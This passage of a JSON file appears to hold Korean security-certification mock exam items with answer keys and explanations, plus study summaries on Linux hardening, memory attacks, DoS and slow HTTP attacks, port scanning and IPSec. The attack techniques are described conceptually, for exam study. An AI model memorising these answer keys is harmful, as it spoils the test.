      "prompt": "공개키 기반 구조(PKI)에서 사용자에게 인증서를 발급하고 서명하는 주체(CA)와, 사용자의 신원을 직접 확인하고 인증서 발급 신청을 접수받아 CA에 전달하는 등록 주체(RA)의 역할 분담으로 올바른 것은?",
      "choices": [
        "CA는 웹 브라우저이고, RA는 DNS 서버라고 보아야 한다.",
        "사용자는 항상 CA와만 직접 통신하며 RA는 감사업무만 수행한다.",
        "CA는 인증서 발행·폐기를, RA는 대면 신원 확인과 등록 심사를 담당한다",
        "RA가 인증서의 개인키를 직접 생성하여 보관한다.",
        "인증서 폐기 목록(CRL)은 RA가 직접 서명하여 배포한다."
      ],
      "answer": 3,
      "explanation": "인증기관(CA)은 인증서의 발행, 서명, 폐기(CRL 생성)를 수행하는 핵심 발급 기관이며, 등록기관(RA)은 사용자의 신원 검증, 등록 접수 등 행정적 절차를 대행합니다."
    },
    {
      "id": "written_r4_q38",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "비대칭 암호와 대칭 암호의 장점을 결합하여, 대량의 평문 데이터는 고속 대칭키로 암호화하고, 그 대칭키는 수신자의 공개키로 암호화하여 함께 전송하는 기법은?",
      "choices": [
        "전자 서명 (Digital Signature)",
        "블록체인 (Blockchain)",
        "동형 암호 (Homomorphic Encryption)",
        "영지식 증명 (Zero-Knowledge Proof)",
        "전자 봉투 (Digital Envelope)"
      ],
      "answer": 5,
      "explanation": "전자 봉투(Digital Envelope)는 세션키(대칭키)로 메시지를 고속 암호화하고, 그 세션키를 수신자의 공개키로 암호화하여 전송함으로써 속도와 키 분배 편의성을 동시에 달성하는 하이브리드 암호 기법입니다."
    },
    {
      "id": "written_r4_q39",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "위험 관리 전략 중 발생 가능성이 낮으나 피해 규모가 매우 큰 위험에 대해 보험 가입이나 전문 업체 위탁을 통해 손실 책임을 제3자에게 넘기는 방식은?",
      "choices": [
        "위험 전가 (Risk Transfer)",
        "위험 회피 (Risk Avoidance)",
        "위험 무시 (Risk Ignorance)",
        "위험 수용 (Risk Acceptance)",
        "위험 감소 (Risk Reduction)"
      ],
      "answer": 1,
      "explanation": "위험 전가(Risk Transfer)는 보안 보험 가입, 아웃소싱 계약 등을 통해 위험으로 인한 재정적 손실 책임을 외부 기관에 이전하는 전략입니다."
    },
    {
      "id": "written_r4_q40",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "패스워드 기반 키 유도 함수(KDF) 중 레인보우 테이블 공격 및 GPU 기반 병렬 크래킹을 무력화하기 위해 솔트(Salt)와 함께 수만 번 이상의 해시 반복(키 스트레칭)을 표준화한 규격은?",
      "choices": [
        "DES-Crypt",
        "SHA-1 단독",
        "PBKDF2",
        "CRC32",
        "MD5 단독"
      ],
      "answer": 3,
      "explanation": "PBKDF2는 솔트(Salt)를 추가하고 의도적으로 수만 번 이상의 HMAC 반복 연산(Iteration Count)을 거치게 하여 GPU 크래커나 레인보우 테이블 공격을 방어하는 표준 키 유도 함수입니다."
    },
    {
      "id": "written_r4_q41",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보 보호법상 정보주체의 동의 없이도 개인정보를 수집·이용할 수 있는 합법적 요건(제15조 제1항)에 해당하지 않는 것은?",
      "choices": [
        "명백히 정보주체 또는 제3자의 급박한 생명, 신체, 재산의 이익을 위하여 필요하다고 인정되는 경우",
        "정보주체와 체결한 계약의 체결 및 이행을 위하여 불가피하게 필요한 경우",
        "공공기관이 법령 등에서 정하는 소관 업무의 수행을 위하여 불가피한 경우",
        "사업자의 영업 이익 극대화를 위해 빅데이터 분석이 반드시 필요한 경우",
        "법률에 특별한 규정이 있거나 법령상 의무를 준수하기 위하여 불가피한 경우"
      ],
      "answer": 4,
      "explanation": "단순한 영업 이익 증대나 마케팅 목적은 법정 동의 면제 사유가 아니며, 반드시 정보주체의 사전 명시적 동의를 받아야 합니다."
    },
    {
      "id": "written_r4_q42",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보처리자가 개인정보의 안전성 확보조치 기준에 따라 비밀번호를 저장할 때 적용해야 하는 암호화 조치로 올바른 것은?",
      "choices": [
        "공개키(RSA)로 암호화하여 저장해야 한다.",
        "클라이언트에서 마스킹만 적용하면 된다.",
        "평문으로 저장하되 접근 권한만 차단하면 된다.",
        "일방향 암호화(해시+솔트)를 적용해 저장한다.",
        "양방향 대칭키(AES)로 암호화해야 한다."
      ],
      "answer": 4,
      "explanation": "안전성 확보조치 기준 제7조에 따라 비밀번호는 관리자라 할지라도 원본을 알 수 없도록 안전한 일방향 암호화(One-Way Hash with Salt)를 적용하여 저장해야 합니다."
    },
    {
      "id": "written_r4_q43",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보 보호법상 개인정보 영향평가(PIA)를 의무적으로 수행해야 하는 대상 기준으로 올바른 것은?",
      "choices": [
        "개인정보를 처리하는 모든 민간 기업과 공공기관",
        "50만명 이상 고유식별정보·민감정보 또는 500만명 이상 처리 기관",
        "연 매출 100억 원 이상인 모든 기업과 단체",
        "상장된 모든 금융기관과 보험사·증권사 전체",
        "직원 수 50인 이상인 모든 공공기관과 지자체"
      ],
      "answer": 2,
      "explanation": "개인정보 영향평가는 공공기관을 대상으로 의무화되어 있으며, 50만 명 이상의 민감정보/고유식별정보 처리 시스템 또는 500만 명 이상의 개인정보 연계·구축 시스템 등이 법정 의무 대상입니다."
    },
    {
      "id": "written_r4_q44",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "정보통신망법상 침해사고가 발생한 정보통신서비스 제공자가 과학기술정보통신부장관 또는 한국인터넷진흥원(KISA)에 신고해야 하는 기한으로 올바른 것은?",
      "choices": [
        "침해사고 발생을 안 때 즉시",
        "5일 이내",
        "10일 이내",
        "해당 월말까지",
        "72시간 이내"
      ],
      "answer": 1,
      "explanation": "정보통신망 이용촉진 및 정보보호 등에 관한 법률 제48조의3에 따라 정보통신서비스 제공자는 침해사고가 발생하였을 때에는 즉시(안 때로부터 24시간 이내) 과기정통부 또는 KISA에 신고하여야 합니다."
    },
    {
      "id": "written_r4_q45",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "전자금융거래법상 전자금융사고(해킹, 전산장애 등)로 인해 이용자에게 손해가 발생한 경우 금융회사 또는 전자금융업자의 배상 책임에 관한 원칙으로 올바른 것은?",
      "choices": [
        "모든 사고는 국가가 전액 배상한다고 보아야 한다.",
        "배상 한도는 1인당 100만 원으로 제한된다고 본다.",
        "금융회사는 어떤 경우에도 일체 면책된다고 본다.",
        "금융회사는 원칙적으로 무과실 책임을 지고, 이용자의 고의·중과실이 입증될 때만 면책",
        "이용자가 금융회사의 고의를 직접 입증해야만 배상받을 수 있다고 본다."
      ],
      "answer": 4,
      "explanation": "전자금융거래법 제9조에 따라 금융회사 및 전자금융업자는 무과실 손해배상 책임을 지며, 이용자에게 고의나 중과실(비밀번호 누설 등)이 있음을 금융회사가 직접 입증하지 못하면 책임을 면할 수 없습니다."
    },
    {
      "id": "written_r4_q46",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "ISMS-P 인증 제도에서 인증의 유효기간과 매년 받아야 하는 사후 심사에 대한 설명으로 올바른 것은?",
      "choices": [
        "유효기간은 5년이며 사후심사는 생략된다고 본다.",
        "유효기간은 2년이며 사후심사는 격년으로 받는다.",
        "유효기간은 영구적이며 결함 발견 시에만 심사한다고 본다.",
        "유효기간은 1년이며, 매년 최초심사를 재수행한다.",
        "인증 유효기간은 3년이며, 매년 1회 이상 사후심사를 받아야 한다."
      ],
      "answer": 5,
      "explanation": "ISMS 및 ISMS-P 인증의 유효기간은 발급일로부터 3년이며, 인증 취득 기업은 인증 유효성을 지속적으로 유지하기 위해 매년 1회 이상 사후심사를 받아야 합니다."
    },
    {
      "id": "written_r4_q47",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보 보호법상 정보주체의 동의 획득 시 14세 미만 아동의 개인정보를 처리하기 위해 법정대리인의 동의를 받아야 하는 최소 정보는?",
      "choices": [
        "법정대리인의 성명·연락처 등 동의에 필요한 최소 정보",
        "법정대리인의 직장 주소와 연봉 정보",
        "가족관계증명서 원본 제출을 필수로 요구",
        "법정대리인의 주민등록번호 및 신용카드 정보",
        "아동의 학교와 담임교사의 확인서 제출"
      ],
      "answer": 1,
      "explanation": "개인정보 보호법 제22조의2에 따라 14세 미만 아동의 개인정보를 처리할 때에는 그 법정대리인의 동의를 받아야 하며, 법정대리인의 동의를 받기 위하여 필요한 최소한의 정보(성명, 연락처 등)는 아동으로부터 직접 수집할 수 있습니다."
    },
    {
      "id": "written_r4_q48",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "정보보호 및 개인정보보호 관리체계(ISMS-P) 구축 시 최고경영진을 위원장으로 구성하여 정보보호 정책 및 예산을 심의·의결하는 기구는?",
      "choices": [
        "노사협의회",
        "정보보호위원회",
        "인사위원회",
        "감사위원회",
        "준법지원팀"
      ],
      "answer": 2,
      "explanation": "ISMS-P 기준 1.1.1(경영진의 참여)에 따라 조직은 최고경영진, CISO, CPO 및 주요 부서장이 참여하는 '정보보호위원회'를 구성하고 정기적으로 회의를 개최하여 정책과 예산을 의결해야 합니다."
    },
    {
      "id": "written_r4_q49",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보 보호법상 가명정보(Pseudonymous Data)의 처리에 관한 설명으로 가장 올바른 것은?",
      "choices": [
        "가명정보는 해외 제3자에게 자유롭게 매매할 수 있다.",
        "통계작성, 과학적 연구, 공익적 기록보존 등의 목적으로 정보주체의 동의 없이 가명정보를 처리할 수 있다.",
        "가명정보는 특정 개인을 알아볼 수 있으므로 어떠한 경우에도 동의 없이 처리할 수 없다.",
        "가명정보를 처리할 때에는 안전성 확보조치를 이행할 필요가 없다.",
        "가명정보는 추가 정보와 결합하여 특정 개인을 재식별하는 행위가 전면 허용된다."
      ],
      "answer": 2,
      "explanation": "개인정보 보호법 제28조의2에 따라 가명정보는 통계작성, 과학적 연구, 공익적 기록보존 등의 목적으로 정보주체의 동의 없이 안전하게 결합 및 처리될 수 있으며, 재식별은 엄격히 금지됩니다."
    },
    {
      "id": "written_r4_q50",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보 유출 사고 발생 시 개인정보보호위원회가 부과할 수 있는 과징금의 상한 기준(개정 개인정보 보호법)으로 올바른 것은?",
      "choices": [
        "전체 매출액의 100분의 3 이하",
        "위반행위 관련 매출액의 100분의 3 이하",
        "연간 영업이익의 100분의 5 이하",
        "정액 5억 원 이하",
        "전체 매출액의 100분의 20 이하"
      ],
      "answer": 1,
      "explanation": "개인정보 보호법 제64조의2 제1항에 따라 기본 상한은 '전체 매출액의 3% 이하'이고, 위반행위와 관련 없는 매출액은 사업자 입증으로 제외합니다. 2026. 9. 11. 시행 개정으로 재범(3년 내)·1천만 명 이상 피해·시정명령 불이행으로 인한 유출등 발생 시 10%(50억원) 가중 상한이 신설되었으나, 이는 요건을 갖출 때만 열리는 예외 상한입니다."
    }
  ],
  "summaries": [
    {
      "type": "content",
      "category": "system",
      "category_name": "시스템 보안",
      "title": "리눅스/유닉스 계정 파일 및 패스워드 암호화 구조",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>/etc/passwd 파일 구조:</strong> 계정명 : 암호(x) : UID : GID : 설명(GECOS) : 홈디렉토리 : 로그인셸 (7개 필드). UID 0은 root 관리자 권한을 의미하며, 일반 사용자의 UID가 0이면 백도어 계정으로 간주.",
        "<strong>/etc/shadow 파일 구조:</strong> 계정명 : 암호해시 : 최종변경일 : 최소사용일 : 최대사용일 : 경고일 : 유예일 : 만료일 : 예약필드 (9개 필드). 소유자 root, 권한 400 또는 000 엄격 통제.",
        "<strong>shadow 파일 암호 식별자($id$salt$hash):</strong> $1(MD5, 128bit 취약), $2a(Blowfish), $5(SHA-256), $6(SHA-512, 리눅스 표준 권장). Salt를 붙여 동일 패스워드라도 해시값이 달라지며 레인보우 테이블 공격을 무력화함.",
        "<strong>불필요한 서비스 계정 셸 제한:</strong> daemon, bin, sys, adm, lp 등 대화형 로그인이 필요 없는 계정은 로그인 셸을 /bin/false 또는 /sbin/nologin으로 지정하여 원격 셸 획득 차단."
      ]
    },
    {
      "type": "content",
      "category": "system",
      "category_name": "시스템 보안",
      "title": "특수 권한 비트(SetUID, SetGID, Sticky Bit)와 기본 권한(umask)",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>SetUID(4000, rwsr-xr-x):</strong> 실행 파일 구동 시 실행자 권한이 아닌 '파일 소유자 권한'으로 프로세스가 실행됨. 관리자 권한 상승 취약점의 주원인. 검색: find / -perm -4000 -type f.",
        "<strong>SetGID(2000, rwxr-sr-x):</strong> 실행 시 '소유 그룹 권한'으로 실행되거나, 디렉토리에 설정 시 내부 생성 파일이 디렉토리 소유 그룹을 자동 상속받음.",
        "<strong>Sticky Bit(1000, rwxrwxrwt):</strong> 공용 디렉토리(/tmp, /var/tmp)에 부여. 누구나 파일 생성이 가능하나, 파일 삭제 및 수정은 오직 '파일 소유자'와 root만 가능.",
        "<strong>기본 umask 계산법:</strong> 일반 파일 기본 최대 권한 666, 디렉토리 777 기준에서 umask 값을 뺀 권한으로 생성. KISA 표준 umask 027 적용 시 디렉토리는 750(rwxr-x---), 파일은 640(rw-r-----)으로 생성되어 Other의 읽기/쓰기/실행 완전 차단."
      ]
    },
    {
      "type": "content",
      "category": "system",
      "category_name": "시스템 보안",
      "title": "PAM(Pluggable Authentication Modules) 인증 모듈 및 제어 플래그",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>PAM 개념:</strong> 애플리케이션의 재컴파일 없이 시스템 인증 정책을 유연하게 교체할 수 있는 플러그인 인터페이스 (/etc/pam.d/ 설정 파일 참조).",
        "<strong>PAM 4대 모듈 타입:</strong> auth(사용자 신원 인증 및 토큰 발급), account(계정 유효성, 만료일, 접근 시간 점검), password(비밀번호 변경 및 복잡도 검증), session(로그인 전후 자원 할당, 마운트, 환경 로깅).",
        "<strong>PAM 4대 제어 플래그 동작 원리:</strong>",
        "• <code>required</code>: 실패 시 최종 결과는 실패로 확정되지만, 보안상 공격자가 실패 원인을 유추하지 못하도록 나머지 모듈을 계속 수행함.",
        "• <code>requisite</code>: 실패 즉시 다음 모듈 수행을 중단하고 즉시 시스템에 실패를 반환함.",
        "• <code>sufficient</code>: 성공 시 이전에 실패한 required 모듈이 없다면 즉시 최종 성공을 확정하고 탈출함. 실패 시 무시하고 다음 단계 진행.",
        "• <code>optional</code>: 성공/실패 여부가 전체 인증 결과에 결정적 영향을 주지 않음 (로깅이나 알림 용도).",
        "<strong>계정 잠금 임계값 설정:</strong> /etc/pam.d/system-auth 파일에 pam_faillock.so (구 pam_tally2)를 deny=5 unlock_time=1200 설정하여 무차별 대입 방어."
      ]
    },
    {
      "type": "content",
      "category": "system",
      "category_name": "시스템 보안",
      "title": "시스템 바이너리·텍스트 로그 구조 및 타임스탬프 분석",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>리눅스 4대 바이너리 로그:</strong>",
        "• <code>/var/log/wtmp</code>: 시스템 성공 로그인/로그아웃 및 재부팅 이력 저장. 확인 명령어: <code>last</code>",
        "• <code>/var/log/utmp</code>: 현재 시스템에 실시간 접속 중인 사용자 상태 저장. 확인 명령어: <code>who, w, users</code>",
        "• <code>/var/log/btmp</code>: 실패한 로그인 시도 이력(무차별 대입 공격 식별). 확인 명령어: <code>lastb</code>",
        "• <code>/var/log/lastlog</code>: 각 계정별 최종 접속 성공 시각 및 출발지 IP 저장. 확인 명령어: <code>lastlog</code>",
        "<strong>주요 텍스트 로그:</strong>",
        "• <code>/var/log/secure</code>: SSH 인증, sudo 실행, PAM 인증 관련 실시간 텍스트 로그.",
        "• <code>/var/log/messages</code>: 커널 및 일반 데몬 전반의 시스템 상태 메시지.",
        "• <code>/var/log/xferlog</code>: vsftpd 등 FTP 파일 송수신 전송 내역.",
        "<strong>파일 시스템 타임스탬프 (MAC Time):</strong>",
        "• <code>atime(Access)</code>: 파일 내용 읽기 시 갱신.",
        "• <code>mtime(Modify)</code>: 파일 내용 변경 시 갱신. (find -mtime -1: 최근 24시간 내 수정 파일 검색).",
        "• <code>ctime(Change)</code>: i-node 메타데이터(소유자, 권한, 크기) 변경 시 갱신. 커널이 직접 기록하므로 utime() 함수로 위·변조 불가능."
      ]
    },
    {
      "type": "content",
      "category": "system",
      "category_name": "시스템 보안",
      "title": "메모리 공격(버퍼 오버플로우·포맷스트링) 및 보안 메커니즘",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>스택 버퍼 오버플로우(Stack Buffer Overflow):</strong> 스택 프레임 구조 [지역변수 버퍼] -> [SFP(Saved Frame Pointer)] -> [RET(Return Address)]에서 경계 검사 없는 취약 함수(strcpy, gets, sprintf) 사용 시 복귀 주소를 악성 셸코드 주소로 덮어써 관리자 권한 획득.",
        "<strong>포맷 스트링 공격(Format String Attack):</strong> printf(user_input)처럼 포맷 스트링 인자 누락 시 %x(스택 메모리 덤프), %n(지금까지 출력된 바이트 수를 지정 메모리에 덮어쓰기)을 악용하여 임의 코드 실행.",
        "<strong>경쟁 조건(Race Condition / TOCTOU):</strong> Time of Check to Time of Use. 자원 권한 점검 시점과 실제 자원 사용 시점 사이의 극미한 시간차를 노려 심볼릭 링크를 대상 파일로 신속히 교체하여 root 권한 파일 탈취.",
        "<strong>메모리 5대 방어 기법:</strong>",
        "• <code>ASLR (Address Space Layout Randomization)</code>: 프로그램 실행 시마다 스택, 힙, 라이브러리 주소를 무작위 난수화.",
        "• <code>DEP / NX (Data Execution Prevention / No-Execute)</code>: 스택 및 힙 메모리 영역의 실행(Execute) 권한을 원천 박탈하여 주입된 셸코드 실행 차단.",
        "• <code>Stack Canary</code>: 지역변수와 SFP 사이에 랜덤 카나리 값을 삽입하여 함수 종료 전 값 변조 감지 시 즉시 프로세스 강제 종료(__stack_chk_fail).",
        "• <code>SafeSEH / SEHOP</code>: 윈도우 환경에서 예외 처리기(SEH) 덮어쓰기 공격 차단.",
        "• <code>ASCII Armor</code>: 공유 라이브러리 주소 상위에 0x00(NULL 바이트)을 포함시켜 문자열 복사 함수를 종료시킴."
      ]
    },
    {
      "type": "content",
      "category": "system",
      "category_name": "시스템 보안",
      "title": "파일 무결성 점검(AIDE·Tripwire) 및 윈도우 이벤트 로그·감사 정책",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>파일 무결성 검증(FIM) 개념:</strong> 중요 파일의 해시값(SHA-256 권장)과 소유자·권한·크기 등 메타데이터를 기준선(Baseline)으로 저장한 뒤 주기적으로 재수집·대조하여 무단 변경·백도어 설치를 탐지. 대표 도구: <code>Tripwire</code>(상용 표준), <code>AIDE</code>(오픈소스), Samhain, md5deep.",
        "<strong>운영 절차:</strong> ① 최초 정상 상태 스냅샷 DB 생성 → ② 주기적 재수집(cron) → ③ 해시 비교 → ④ 변조 탐지 시 관리자 경보. 점검 대상: /etc/passwd, /etc/shadow, /etc/sudoers, /etc/pam.d/*, 웹 루트, 주요 바이너리(/bin, /sbin).",
        "<strong>리눅스 불변 속성:</strong> <code>chattr +i</code>(Immutable)는 root 조차 수정·삭제·이름변경·링크 생성이 불가하며, <code>chattr +a</code>(Append only)는 추가만 허용. <code>lsattr</code>로 속성 확인. 무결성 도구와 병행해야 실효적.",
        "<strong>윈도우 이벤트 로그 3종:</strong> Application, System, Security 로그가 <code>%SystemRoot%\\System32\\winevt\\Logs</code>에 .evtx로 저장되며, <code>Event Viewer</code>·<code>wevtutil</code>로 조회.",
        "<strong>핵심 보안 감사 이벤트 ID:</strong> <code>4624</code>(로그온 성공), <code>4625</code>(로그온 실패), <code>4634</code>(로그오프), <code>4672</code>(특권 사용), <code>4719</code>(감사 정책 변경), <code>4720</code>(계정 생성), <code>4726</code>(계정 삭제), <code>4740</code>(계정 잠금). 실패한 로그온이 짧은 시간에 반복되면 무차별 대입 공격 신호.",
        "<strong>감사 정책(Audit Policy) 설정:</strong> 계정 로그온 이벤트, 계정 관리, 정책 변경, 특권 사용, 개체 액세스, 프로세스 추적 항목을 성공·실패 모두 감사하도록 설정하고, 로그 덮어쓰기 방지 및 최대 로그 크기를 조정.",
        "<strong>레지스트리 보안 점검:</strong> <code>HKLM\\SAM</code>(계정 해시), <code>HKLM\\SECURITY</code>(LSA 비밀), <code>LMCompatibilityLevel</code> 3 이상(LM/NTLMv1 차단), <code>Run</code>/<code>RunOnce</code> 키(자동 실행 악성코드) 상시 점검.",
        "<strong>로그 보존·위변조 방지:</strong> 접속기록 최소 1년(5만 명 이상 민감·고유식별정보 처리 시 2년) 보관, 원격 로그 서버(rsyslog/syslog-ng)로 이중 전송, 분석 전 <code>NTP</code> 시간 동기화로 타임스탬프 신뢰성 확보."
      ]
    },
    {
      "type": "content",
      "category": "system",
      "category_name": "시스템 보안",
      "title": "접근통제 3요소·정책 모델(DAC·MAC·RBAC) 및 인증·SSO 기법",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>접근통제 3단계:</strong> 인증(Authentication, 주체 신원 확인) → 인가(Authorization, 객체별 권한 부여) → 계정관리(Accounting, 사용 이력 추적). 인증 요소는 아는 것(패스워드·PIN), 가진 것(OTP·스마트카드·공인인증서), 존재하는 것(지문·홍채·정맥)이며 2개 이상 조합 시 다중 인증(MFA).",
        "<strong>DAC (임의적 접근통제):</strong> 객체 소유자가 <code>GRANT/REVOKE</code>로 권한을 임의 부여. 유연하지만 권한 확산(권한 전이)과 관리 복잡성 문제. 유닉스 rwx 권한, DB 객체 권한이 대표.",
        "<strong>MAC (강제적 접근통제):</strong> 주체·객체에 부여된 보안 레이블(기밀등급)을 비교하여 시스템이 강제 판정하며 사용자는 변경 불가. BLP(기밀성)·Biba(무결성)·격자(Lattice) 모델 기반, 군·정부 환경 적용.",
        "<strong>RBAC (역할기반 접근통제):</strong> 직무·역할에 권한 집합을 매핑하고 사용자에게 역할을 부여. 최소권한·직무분리(Separation of Duty) 구현에 최적이며 인사 이동 시 역할만 교체. ABAC는 속성(시간·위치·부서) 기반으로 더 세밀한 통제.",
        "<strong>OTP 방식 구분:</strong> <code>HOTP</code>(RFC 4226, 이벤트 카운터 기반 — 버튼을 누를 때마다 증가) vs <code>TOTP</code>(RFC 6238, 시간 동기 기반 — 30초마다 갱신). 질의-응답(Challenge-Response) 방식은 서버가 난수를 제시하고 단말이 서명·해시하여 응답.",
        "<strong>SSO (Single Sign-On):</strong> 한 번 인증으로 다수 시스템 접근. <code>Kerberos</code>(대칭키 티켓: AS에서 TGT 발급 → TGS에서 서비스 티켓 발급 → AP 교환), SAML(XML 어서션), OAuth 2.0(인가 위임), OIDC(인증 계층). SSO는 단일 실패점이므로 2차 인증 병행이 필수.",
        "<strong>커버로스 3단계:</strong> ① AS-REQ/AS-REP로 <code>TGT</code>(Ticket Granting Ticket) 획득 → ② TGS-REQ/TGS-REP로 서비스별 티켓 획득 → ③ AP-REQ/AP-REP로 서비스 접근. KDC가 신뢰기관이며 티켓에 타임스탬프를 넣어 재전송 공격을 차단.",
        "<strong>접근통제 기본 원칙:</strong> 최소권한(Least Privilege), 직무분리, Need-to-Know(알 필요성), 심층 방어, 기본 거부(Default Deny), 실패 안전(Fail-Safe)."
      ]
    },
    {
      "type": "content",
      "category": "network",
      "category_name": "네트워크 보안",
      "title": "TCP 3-Way Handshake 및 L4 DoS/DDoS 공격 메커니즘",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>TCP 정상 연결 수립 (3-Way Handshake):</strong> Client -> [SYN] -> Server -> [SYN+ACK] -> Client -> [ACK] -> Server (ESTABLISHED).",
        "<strong>SYN Flooding 공격 원리:</strong> 공격자가 출발지 IP를 스푸핑하거나 ACK 패킷을 의도적으로 회신하지 않아, 서버의 백로그 큐(Backlog Queue)에 SYN_RECEIVED 상태의 Half-Open 연결을 대량 누적시켜 정상 접속 고갈 유발.",
        "<strong>SYN Flooding 방어 대책:</strong> SYN Cookie 활성화 (연결 정보를 서버 메모리가 아닌 TCP Sequence Number에 인코딩), 백로그 큐 크기 확장(net.ipv4.tcp_max_syn_backlog), SYN_RECV 타임아웃 단축.",
        "<strong>기타 주요 L4 DoS 공격 유형:</strong>",
        "• <code>Land Attack</code>: 패킷의 출발지 IP/Port와 목적지 IP/Port를 희생자 자신의 IP/Port로 동일하게 조작하여 자기 자신과 무한 루프 연결 시도 유발.",
        "• <code>Smurf Attack</code>: 출발지 IP를 희생자 IP로 위조한 뒤 다이렉트 브로드캐스트 주소로 대량의 ICMP Echo Request 전송. 서브넷 내 모든 호스트가 희생자에게 일제히 ICMP Echo Reply 증폭 전송.",
        "• <code>TearDrop Attack</code>: IP 단편화 재조합 시 오프셋(Offset) 값을 의도적으로 중첩/왜곡시켜 패킷 재조합 단계에서 시스템 크래시 유발.",
        "• <code>Ping of Death</code>: 규정된 최대 IP 패킷 크기(65,535 바이트)를 초과하는 거대 ICMP 패킷을 단편화 전송하여 버퍼 오버플로우 유발."
      ]
    },
    {
      "type": "content",
      "category": "network",
      "category_name": "네트워크 보안",
      "title": "L7 애플리케이션 서비스 거부 공격 및 슬로우 어택 기법",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>Slowloris (Slow HTTP Header):</strong> HTTP 요청 헤더의 끝을 알리는 개행문자(\\r\\n\\r\\n)를 전송하지 않고 끝없이 지연된 비정상 헤더 필드를 주기적으로 전송하여 웹 서버의 동시 연결 스레드/프로세스 슬롯 고갈.",
        "<strong>RUDY (Slow HTTP POST):</strong> Content-Length를 수만 바이트로 크게 지정한 후, HTTP Body 데이터를 1바이트씩 극도로 느린 간격으로 쪼개어 전송하여 연결 유지 강제.",
        "<strong>Slow HTTP Read Attack:</strong> 클라이언트의 TCP 수신 윈도우 크기(Window Size)를 0으로 유지하거나 극도로 작게 설정하여 웹 서버가 응답 데이터를 보내지 못하고 대기 상태에 빠지게 함.",
        "<strong>대응 방안:</strong> 웹 서버의 최소 데이터 전송 속도 제한(RequestReadTimeout 설정), 동시 연결 수 제한, L7 WAF를 통한 비정상 HTTP 연결 조기 차단."
      ]
    },
    {
      "type": "content",
      "category": "network",
      "category_name": "네트워크 보안",
      "title": "포트 스캔(Port Scan) 기법 및 RFC 793 스텔스 스캔 원리",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>TCP Open Scan (TCP Connect):</strong> 완전한 3-Way Handshake를 수립하여 포트 개방 여부 확인. 관리자 권한이 불필요하나 대상 서버의 접속 로그에 완전한 IP 연결 기록이 남음.",
        "<strong>TCP Half-Open Scan (SYN Scan):</strong> SYN 전송 -> 서버가 SYN+ACK 응답 시 포트 열림(Open) 판단 후 즉시 RST 전송하여 연결 강제 종료. 완전한 세션이 수립되지 않아 서버에 로그가 남지 않는 대표적 스텔스 스캔.",
        "<strong>RFC 793 기반 스텔스 스캔 (UNIX 계열 대상):</strong>",
        "• <code>FIN Scan</code>: FIN 플래그만 세팅하여 전송.",
        "• <code>Null Scan</code>: 모든 플래그를 0(비트 없음)으로 전송.",
        "• <code>Xmas Scan</code>: FIN, PSH, URG 플래그를 모두 1로 세팅하여 전송 (크리스마스 트리처럼 불이 켜짐).",
        "• <strong>결과 판정 규칙:</strong> 포트가 닫힌(Closed) 경우 서버는 <code>RST+ACK</code>를 회신함. 포트가 열린(Open) 경우 패킷을 무시하고 <code>무응답(No Response)</code>함."
      ]
    },
    {
      "type": "content",
      "category": "network",
      "category_name": "네트워크 보안",
      "title": "IPSec 프로토콜 구조(AH·ESP) 및 IKE 키 교환 메커니즘",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>IPSec 개요:</strong> 네트워크 계층(IP L3)에서 기밀성, 무결성, 송신처 인증을 제공하는 VPN 표준 보안 프로토콜 세트.",
        "<strong>AH (Authentication Header, 프로토콜 51):</strong> 송신처 인증 및 데이터 무결성 보장. 암호화(기밀성)는 제공하지 않음. IP 헤더까지 해시 검증에 포함하므로 IP 주소가 변환되는 NAT(공유기) 환경을 통과할 수 없음.",
        "<strong>ESP (Encapsulating Security Payload, 프로토콜 50):</strong> 기밀성(암호화), 무결성, 인증을 모두 제공. 페이로드 데이터를 대칭키로 암호화. NAT-Traversal(UDP 4500) 지원.",
        "<strong>동작 모드 2종:</strong>",
        "• <code>전송 모드(Transport Mode)</code>: 원래의 IP 헤더는 유지하고 상위 페이로드(TCP/UDP 데이터)만 암호화. 종단 호스트 간 통신(Host-to-Host)에 사용.",
